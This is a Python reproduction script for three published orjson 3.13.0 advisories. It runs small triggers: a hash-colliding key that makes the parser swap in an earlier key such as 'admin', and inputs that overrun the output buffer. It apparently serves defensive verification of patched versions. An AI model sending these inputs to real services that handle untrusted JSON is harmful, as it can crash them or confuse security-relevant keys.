"""The published orjson 3.13.0 flaws, as small triggers; run inside a throwaway container with PYTHONMALLOC=debug
(it turns a heap overflow into an abort). Prints one line per advisory: `<id> reproduces` (memory abort or the wrong
key), `<id> clean`, or `<id> error <why>` (the trigger itself failed: it proves nothing).

- GHSA-8w9h-qcf8-jg86: two keys with one cache hash; the second document gets the first one's key (Trail of Bits'
  example, blog.trailofbits.com 2026-12-10).
- GHSA-gxwc-9pfr-x84p: a list of long escaped strings followed by numbers overruns the output buffer.
- GHSA-x24x-6cph-g679: closing brackets of nested arrays overrun the output buffer.
"""

import subprocess
import sys

TRIGGERS = {
    "GHSA-8w9h-qcf8-jg86": """
import orjson
orjson.loads(b'{"admin":false}')
assert orjson.loads(b'{"group:tkim2bobgfja6gmln7n":true}') == {"group:tkim2bobgfja6gmln7n": True}
""",
    "GHSA-gxwc-9pfr-x84p": """
import orjson
for strings, items, length, number in (
    (8, 100, 302, -2.2250738585072014e-308),
    (9, 100, 574, -1.2345678901234567e-300),
    (9, 300, 1157, -9223372036854775808),
):
    orjson.dumps([chr(1) * length] * strings + [number] * (items - strings))
""",
    "GHSA-x24x-6cph-g679": """
import orjson
for depth in range(1, 253):  # inside the recursion limit of both libraries
    for width in (1, 2, 8, 64, 512):
        value = []
        for _ in range(depth):
            value = [value]
        orjson.dumps([value] * width)
""",
}

if __name__ == "__main__":
    for advisory, code in TRIGGERS.items():
        run = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, check=False)
        last = (run.stderr.strip().splitlines() or [""])[-1]
        if run.returncode == 0:
            print(advisory, "clean")
        elif run.returncode < 0 or last.startswith("AssertionError"):
            print(advisory, "reproduces")
        else:
            print(advisory, "error", last[:200])
